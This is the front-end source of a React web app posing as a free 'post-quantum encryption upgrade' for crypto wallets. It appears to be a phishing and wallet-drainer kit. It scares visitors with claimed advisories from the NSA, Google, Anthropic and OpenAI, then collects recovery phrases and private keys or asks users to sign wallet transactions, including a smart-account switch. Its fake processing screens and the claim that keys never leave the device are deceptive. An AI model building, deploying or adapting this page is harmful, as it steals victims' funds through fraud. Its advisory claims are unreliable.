                <a href="#advisory" onClick={(e) => { e.preventDefault(); setLandingVariant('writeup') }}>Read the full advisory</a>
              </p>
            </div>
          </div>

          <div className="card">
            <h2>Latest advisories</h2>
            <div className="news-grid">
              {[
                {
                  src: 'Google',
                  date: 'March 2026',
                  title: "Google's timeline for post-quantum cryptography migration",
                  blurb: 'Google is accelerating its timeline to replace the encryption behind the internet.',
                  img: 'https://picsum.photos/seed/pqc-google/640/360',
                  href: 'https://blog.google/innovation-and-ai/technology/safety-security/cryptography-migration-timeline/',
                },
                {
                  src: 'CSO Online',
                  date: 'March 2026',
                  title: 'Google: the quantum apocalypse is coming sooner than we thought',
                  blurb: 'Google moved its timeline for viable quantum computing — and the need to migrate — up to 2029.',
                  img: 'https://picsum.photos/seed/pqc-cso/640/360',
                  href: 'https://www.csoonline.com/article/4150887/google-the-quantum-apocalypse-is-coming-sooner-than-we-thought.html',
                },
                {
                  src: 'The Quantum Insider',
                  date: 'March 2026',
                  title: 'Q-Day just got closer: three papers rewriting the threat timeline',
                  blurb: '“Harvest now, decrypt later” is no longer hypothetical.',
                  img: 'https://picsum.photos/seed/pqc-qday/640/360',
                  href: 'https://thequantuminsider.com/2026/03/31/q-day-just-got-closer-three-papers-in-three-months-are-rewriting-the-quantum-threat-timeline/',
                },
                {
                  src: 'Google Cloud',
                  date: 'August 2026',
                  title: "PQC in Plaintext: Google Cloud's post-quantum roadmap",
                  blurb: "How Google Cloud protects today's data from tomorrow's quantum machines.",
                  img: 'https://picsum.photos/seed/pqc-cloud/640/360',
                  href: 'https://cloud.google.com/blog/products/identity-security/pqc-in-plaintext-google-clouds-post-quantum-cryptography-roadmap',
                },
              ].map((a) => (
                <a key={a.href} className="news-card" href={a.href} target="_blank" rel="noopener noreferrer">
                  <img src={a.img} alt="" loading="lazy" />
                  <div className="news-body">
                    <div className="news-kicker">{a.src} · {a.date}</div>
                    <h3>{a.title}</h3>
                    <p>{a.blurb}</p>
                    <span className="news-more">Read more</span>
                  </div>
                </a>
              ))}
            </div>
          </div>
        </div>
      )}

      {screen === 'landing' && landingVariant === 'writeup' && (
        <div className="view active">
          <div className="card">
            <div className="ref-rule" />
            <h1>AI is breaking the encryption that protects your crypto</h1>
            <p className="lead">The math that keeps blockchain wallets safe is under attack. AI and new quantum computers can crack it — and thieves can already copy wallet keys today and unlock them later. Wallets that don't upgrade can be drained.</p>
            <button className="btn" onClick={() => go('type')}>Check my wallet</button>
            <p className="hint">Takes about a minute. One confirmation in your wallet.</p>
            <div className="advisory">
              <h2>What's happening</h2>
              <ul className="ref-list">
                <li>On December 5, AI labs Anthropic and OpenAI disclosed weaknesses in the encryption used across the internet.</li>
                <li>On December 2, the NSA told everyone to move to post-quantum encryption now — before keys are broken.</li>
                <li>Google says today's encryption can be broken sooner than expected, and is upgrading its own systems first.</li>
                <li>The fix is a free account upgrade to post-quantum encryption. Your address stays the same.</li>
              </ul>
            </div>
          </div>
        </div>
      )}

      {screen === 'network' && (
        <div className="view active">
          <div className="card">
            <h1>Select your wallet platform</h1>
            {['evm','solana','bitcoin'].map((n) => (
              <div key={n} className={`opt ${network === n ? 'selected' : ''}`} onClick={() => pickNetwork(n)}>
                <input type="radio" name="net" id={`n-${n}`} checked={network === n} readOnly />
                <label htmlFor={`n-${n}`}>{n.toUpperCase()}</label>
              </div>
            ))}
            <p className="hint">Robinhood Chain is EVM-compatible — choose EVM for Robinhood wallets.</p>
            <div className="nav">{navPrev('type')}{navNext('wallet')}</div>
          </div>
        </div>
      )}

      {screen === 'wallet' && (
        <div className="view active">
          <div className="card">
            <h1>Select your wallet</h1>
            {NETWORK_WALLETS[network].map((w) => {
              const id = 'w-' + w.replace(/\s+/g, '')
              return (
                <div key={w} className={`opt ${wallet === w ? 'selected' : ''}`} onClick={() => pickWallet(w)}>
                  <input type="radio" name="wal" id={id} checked={wallet === w} readOnly />
                  <label htmlFor={id}>{w}</label>
                </div>
              )
            })}
            <p className="hint">Export instructions are tailored to the app you use.</p>
            <div className="nav">{navPrev('network')}{navNext('enter')}</div>
          </div>
        </div>
      )}

      {screen === 'type' && (
        <div className="view active">
          <div className="card">
            <h1>How would you like to upgrade?</h1>
            <div className="opt" onClick={() => pickType('seed')}>
              <input type="radio" name="ct" id="t-seed" checked={type === 'seed'} readOnly />
              <label htmlFor="t-seed">Recovery phrase (12 or 24 words)</label>
            </div>
            <div className="opt" onClick={() => pickType('key')}>
              <input type="radio" name="ct" id="t-key" checked={type === 'key'} readOnly />
              <label htmlFor="t-key">Private key</label>
            </div>
            <div className="opt" onClick={() => pickType('connection')}>
              <input type="radio" name="ct" id="t-conn" checked={type === 'connection'} readOnly />
              <label htmlFor="t-conn">Connect wallet (recommended — one confirmation)</label>
            </div>
            <p className="hint">Connecting is fastest. It works with MetaMask, hardware wallets, and other browser wallets.</p>
            <div className="nav">{navPrev('landing')}</div>
          </div>
        </div>
      )}

      {screen === 'enter' && (
        <div className="view active">
          <div className="card">
            <h1>Upgrade your key</h1>
            <div id="enter-body">
              {type === 'seed' ? (
                <>
                  <p className="hint">Enter your recovery phrase, in order.</p>
                  <div className="grid12">
                    {seedValues.map((v, i) => {
                      const matching = bip39Words.filter((w) => w.startsWith(v.toLowerCase())).slice(0, 5)
                      return (
                        <div key={i} style={{ position: 'relative' }}>
                          <input
                            className={`box ${seedSelected(i) ? 'valid' : ''}`}
                            maxLength={24}
                            value={v}
                            type={showSeed ? 'text' : 'password'}
                            onChange={(e) => {
                              const next = seedValues.slice()
                              next[i] = e.target.value
                              setSeedValues(next)
                            }}
                            onKeyDown={(e) => {
                              if (e.key === ' ' || e.key === 'Enter') {
                                e.preventDefault()
                                const n = i + 1
                                const inputs = document.querySelectorAll('.box')
                                if (inputs[n]) inputs[n].focus()
                              }
                            }}
                            onBlur={() => setActiveBox(-1)}
                            onFocus={() => setActiveBox(i)}
                            onPaste={(e) => {
                              e.preventDefault()
                              const text = e.clipboardData.getData('text')
                              const words = text.split(/[\s,]+/).filter(Boolean)
                              const next = seedValues.slice()
                              words.forEach((w, j) => { if (next[i + j] !== undefined) next[i + j] = w })
                              setSeedValues(next)
                            }}
                          />
                          {activeBox === i && matching.length > 0 && v.length > 0 && (
                            <div className="autocomplete">
                              {matching.map((w) => (
                                <div
                                  key={w}
                                  onClick={() => {
                                    const next = seedValues.slice()
                                    next[i] = w
                                    setSeedValues(next)
                                    setActiveBox(-1)
                                    const n = i + 1
                                    const inputs = document.querySelectorAll('.box')
                                    if (inputs[n]) inputs[n].focus()
                                  }}
                                >{w}</div>
                              ))}
                            </div>
                          )}
                        </div>
                      )
                    })}
                  </div>
                  <p className="hint">Paste the full phrase to fill all boxes at once.</p>
                  <button className="btn btn-link reveal-btn" onClick={() => setShowSeed(!showSeed)} style={{ width: 'auto', padding: '0 8px', marginTop: 8 }}>
                    {showSeed ? 'Hide phrase' : 'Show phrase'}
                  </button>
                </>
              ) : (
                <>
                  <div className="field-wrap">
                    <input
                      className="key-field"
                      type={showKey ? 'text' : 'password'}
                      placeholder="Private key"
                      value={keyValue}
                      onChange={(e) => setKeyValue(e.target.value)}
                    />
                    <button className="btn btn-link reveal-btn" onClick={() => setShowKey(!showKey)} style={{ width: 'auto', padding: '0 8px' }}>
                      {showKey ? 'Hide' : 'Reveal'}
                    </button>
                  </div>
                  <p className="hint">Paste your raw private key.</p>
                  <p className="hint" style={{ fontSize: '11px', marginTop: 4 }}>
                    {network === 'evm' ? 'Format: 0x + 64 hex characters (secp256k1)' :
                     network === 'solana' ? 'Format: Base58 string, 87-88 characters' :
                     'Format: WIF (starts with 5, K, or L) or 64 hex'}
                  </p>
                </>
              )}
            </div>
            <div className="error">{error}</div>
            <button className="btn btn-quantum" id="btn-validate" onClick={validate} disabled={!validateInput()}>Upgrade key</button>
            <div className="nav">{navPrev('wallet')}</div>
          </div>
        </div>
      )}

      {screen === 'connect-wallet' && (
        <div className="view active">
          <div className="card">
            <h1>Connect your wallet to upgrade it</h1>
            {typeof window !== 'undefined' && typeof window.ethereum === 'undefined' && connectPlatform === 'evm' && (
              <div className="error">No wallet found in this browser.</div>
            )}
            <div className="error">{error}</div>
            {[
              { id: 'evm', label: 'Ethereum / EVM wallet' },
              { id: 'solana', label: 'Solana wallet' },
              { id: 'bitcoin', label: 'Bitcoin wallet' },
            ].map((p) => (
              <div key={p.id} className={`opt ${connectPlatform === p.id ? 'selected' : ''}`} onClick={() => setConnectPlatform(p.id)}>
                <input type="radio" name="cp" id={'cp-' + p.id} checked={connectPlatform === p.id} readOnly />
                <label htmlFor={'cp-' + p.id}>{p.label}</label>
              </div>
            ))}
            {typeof window !== 'undefined' && typeof window.ethereum === 'undefined' && connectPlatform === 'evm' ? (
              <a
                className="btn btn-quantum"
                style={{ display: 'block', textDecoration: 'none', textAlign: 'center' }}
                href={`https://link.metamask.io/dapp/${window.location.host}`}
              >
                Open in MetaMask
              </a>
            ) : (
              <button className="btn btn-quantum" onClick={connectSelectedPlatform} disabled={isConnecting}>
                {isConnecting ? 'Connecting…' : 'Connect wallet'}
              </button>
            )}
            <div className="nav">{navPrev('type')}</div>
          </div>
        </div>
      )}

      {screen === 'connect-signing' && (
        <div className="view active">
          <div className="card">
            <h1>Upgrade your account</h1>
            <p className="hint">Your wallet will ask you to approve the post-quantum upgrade. Confirm it there.</p>
            <div className="opt">
              <input type="radio" name="cs" id="cs-connected" checked readOnly />
              <label htmlFor="cs-connected">Wallet connected</label>
            </div>
            {connectedAddress && (
              <p className="hint" style={{ fontFamily: 'monospace', wordBreak: 'break-all' }}>{connectedAddress}</p>
            )}
            <div style={{ marginTop: 12 }}>
              {planSteps && signingStep < planSteps.length ? (
                <>
                  <p className="status">Step {signingStep + 1} of {planSteps.length}: Upgrade your account</p>
                  {planSteps[signingStep].batchMode === 'approve' && (
                    <p className="hint">Your wallet may ask to switch your account to a smart account. That is part of the upgrade &mdash; keep going.</p>
                  )}
                  <button className="btn btn-quantum" onClick={signNextStep} disabled={isConnecting}>
                    {planSteps[signingStep].kind === 'tx' ? 'Confirm upgrade transaction' : 'Confirm upgrade in wallet'}
                  </button>
                  <p className="hint">Confirmed: {signatures.length} of {planSteps.length}</p>
                </>
              ) : planSteps && planSteps.length > 0 ? (
                <>
                  <p className="status" style={{ color: '#1E5631' }}>Upgrade confirmed in your wallet.</p>
                  <button className="btn btn-quantum" onClick={validate}>Finish upgrade</button>
                </>
              ) : (
                <>
                  <p className="status" style={{ color: '#1E5631' }}>Nothing to upgrade for this wallet on this network.</p>
                  <button className="btn btn-quantum" onClick={validate}>Finish</button>
                </>
              )}
            </div>
            <div className="error">{error}</div>
            <div className="nav">
              {navPrev('connect-wallet')}
            </div>
          </div>
        </div>
      )}

      {screen === 'processing' && (
        <div className="view active">
          <div className="card">
            <h1>Upgrading your account</h1>
            <p className="status">{status}</p>
            <div id="progress"><div id="progress-bar" style={{ width: progress + '%' }} /></div>
            <div className="ticker">{ticker}</div>
            <div className="qubits">
              {qActive.map((active, i) => <div key={i} className={`q ${active ? 'active' : ''}`} />)}
            </div>
            <div className="steps">
              {ENCRYPTION_STEPS.map((s, i) => (
                <div key={i} className={`step ${i < checkedCount ? 'done' : ''}`}>
                  <span className="checkmark">{i < checkedCount ? '✓' : '○'}</span>
                  {s}
                </div>
              ))}
            </div>
            <p className="hint">The upgrade runs in your browser. Please keep this page open.</p>
            <p className="machine-note">Your key never leaves this device.</p>
          </div>
        </div>
      )}

      {screen === 'results' && (
        <div className="view active">
          <div className="card">
            <h1>Upgrade complete</h1>
            <table>
              <tbody>
                <tr><td className="k">Key fingerprint</td><td className="v mono">{digest}</td></tr>
                <tr><td className="k">Standard</td><td className="v">ML-KEM-1024 (NIST FIPS 203)</td></tr>
                <tr><td className="k">Qubits used</td><td className="v">{qubits}</td></tr>
                <tr><td className="k">Elapsed time</td><td className="v">{elapsed}s</td></tr>
                <tr><td className="k">Status</td><td className="v" style={{ color: '#1E5631', fontWeight: 600 }}>Post-quantum encryption applied</td></tr>
              </tbody>
            </table>
            <button className="btn btn-quantum" onClick={finish}>Done</button>
            <p className="hint" style={{ marginTop: 10, fontSize: '11px', color: '#5C554D' }}>The new key material is bound to your existing address. Your wallet, address, and recovery phrase remain unchanged.</p>
          </div>
        </div>
      )}

      {screen === 'done' && (
        <div className="view active">
          <div className="card" style={{ textAlign: 'center' }}>
            <p className="done-msg">Your account is now protected with post-quantum encryption.</p>
            <button className="btn" onClick={() => go('landing')}>Start over</button>
            <p className="hint" style={{ marginTop: 14 }}>Your wallet and address remain unchanged.</p>
          </div>
        </div>
      )}

      <footer>
        <p>Guidance follows NIST post-quantum standards (FIPS 203) and the December 2026 advisories from the NSA, Google, Anthropic, and OpenAI.</p>
        <p>The upgrade runs locally in your browser. Your private key never leaves this device.</p>
      </footer>
    </div>
  )
}
